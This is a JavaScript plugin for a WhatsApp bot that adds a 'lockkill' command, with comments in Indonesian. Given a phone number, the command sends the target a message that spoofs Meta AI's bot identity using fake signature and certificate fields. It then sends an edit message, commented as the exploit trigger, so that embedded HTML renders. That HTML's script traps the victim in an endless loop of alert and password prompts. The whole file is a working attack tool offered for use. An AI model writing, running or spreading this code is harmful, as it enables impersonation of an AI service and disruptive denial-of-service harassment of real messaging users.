import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
// ===== PAYLOAD ENGINE =====
async function Xanz(sock, target) {
  var metaAiJid = "13135550002@s.whatsapp.net";
  var botId = "XANZ" + Date.now().toString(36).toUpperCase();
  var origId = "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase();

  // Gw benerin string HTML dan JS-nya biar gak error pas di-render
  var XanzHTML = \`<!DOCTYPE html>
<html>
<head><meta name="viewport" content="width=device-width, initial-scale=1.0"></head>
<body style="background:#0a0a0a;color:#fff;text-align:center;padding-top:20%;font-family:sans-serif;">
<h1 style="color:#ff0044;">CHAT TERKUNCI</h1>
<p>XANZ LOCK.<br>Masukkan password untuk melanjutkan.</p>
<script>
setTimeout(function() {
  const pass = prompt("☠️ LOCKCHAT XANZ ☠️\\\\n\\\\nMasukin Password dulu:\\\\nHint: XanzID");
  if (pass === "Xnalznihdeck") {
    alert("WKWK AKHIRNYA BENER!");
  } else {
    while(true) {
      alert("❌ PASSWORD SALAH! TERKUNCI PERMANEN.");
      prompt("XNALZ LOCK");
    }
  }
}, 800);
</script>
</body>
</html>\`;

  var secret = Buffer.alloc(32, 0x01);

  // 1. PESAN UTAMA (BOT FORWARDED MESSAGE)
  var Van = {
    messageContextInfo: {
      deviceListMetadata: {},
      deviceListMetadataVersion: 2,
      messageSecret: secret.toString('base64'),
      botMetadata: {
        messageDisclaimerText: '',
        botResponseId: botId,
        personaId: metaAiJid,
        verificationMetadata: {
          proofs: [{
            version: 1,
            useCase: 1,
            signature: Buffer.alloc(64, 0x01).toString('base64'),
            certificateChain: [
              Buffer.alloc(684, 0x02).toString('base64'),
              Buffer.alloc(892, 0x03).toString('base64')
            ]
          }]
        }
      }
    },
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          submessages: [{
            messageType: 2,
            messageText: 'Lock Chat'
          }],
          unifiedResponse: {
            data: Buffer.from(JSON.stringify({
              __typename: 'XMSGGenAIUnifiedResponse',
              response_id: botId,
              sections: [{
                __typename: 'GenAIUnifiedResponseSection',
                view_model: {
                  __typename: 'GenAISingleLayoutViewModel',
                  primitive: {
                    __typename: 'GenAIaeacdsnwHtmlPrimitive',
                    payload: XanzHTML,
                    trusted_sources: []
                  }
                }
              }]
            })).toString('base64')
          },
          contextInfo: {
            forwardingScore: 1,
            isForwarded: true,
            forwardOrigin: 4,
            messageSecret: secret
          }
        }
      }
    }
  };

  // 2. PESAN EDIT (TRIGGER EXPLOIT)
  var Sxr = {
    messageContextInfo: {
      deviceListMetadata: {},
      deviceListMetadataVersion: 2,
      messageSecret: secret.toString('base64')
    },
    protocolMessage: {
      key: {
        remoteJid: target,
        fromMe: true,
        id: origId
      },
      type: 14, // MESSAGE_EDIT
      timestampMs: Date.now(),
      editedMessage: {
        botForwardedMessage: Van.botForwardedMessage
      }
    }
  };

  try {
    // Kirim Fake AI Message
    await sock.relayMessage(target, Van, {
      messageId: origId,
      participant: { jid: metaAiJid }
    });

    // Jeda 1.5 detik
    await new Promise(function(r) { setTimeout(r, 1500); });

    // Kirim Edit Trigger biar HTML-nya ke-render
    await sock.relayMessage(target, Sxr, {
      participant: { jid: metaAiJid }
    });

  } catch (err) {
    console.error("[Xanz] Error:", err.message);
  }
}

// ===== ROUTER =====
switch (String(command || '').toLowerCase()) {
case 'lockkill': {
  if (!isCreator) {
    await Reply(mess.owner);
    return true;
  }

  if (!q) {
    await Reply('— contoh: ' + prefix + command + ' 628123456789');
    return true;
  }

  var jidx = String(q).replace(/[^0-9]/g, "");
  if (jidx.startsWith('0')) {
    await Reply('— contoh: ' + prefix + command + ' 62 !! (Ganti 0 jadi 62)');
    return true;
  }

  var target = jidx + '@s.whatsapp.net';
  
  await Reply('success! send LockChat to ' + target + '\\n\\nᴛᴏʟᴏɴɢ ᴊᴇᴅᴀ 5ᴍᴇɴɪᴛ sᴇᴛᴇʟᴀʜ ɴɢᴇʙᴜɢ');
  
  await Xanz(conn, target);

  return true;
}
default:
  return false;
}
`;

export default createLegacyCommandPlugin({
  name: 'command:lockkill',
  commands: ['lockkill'],
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: false
});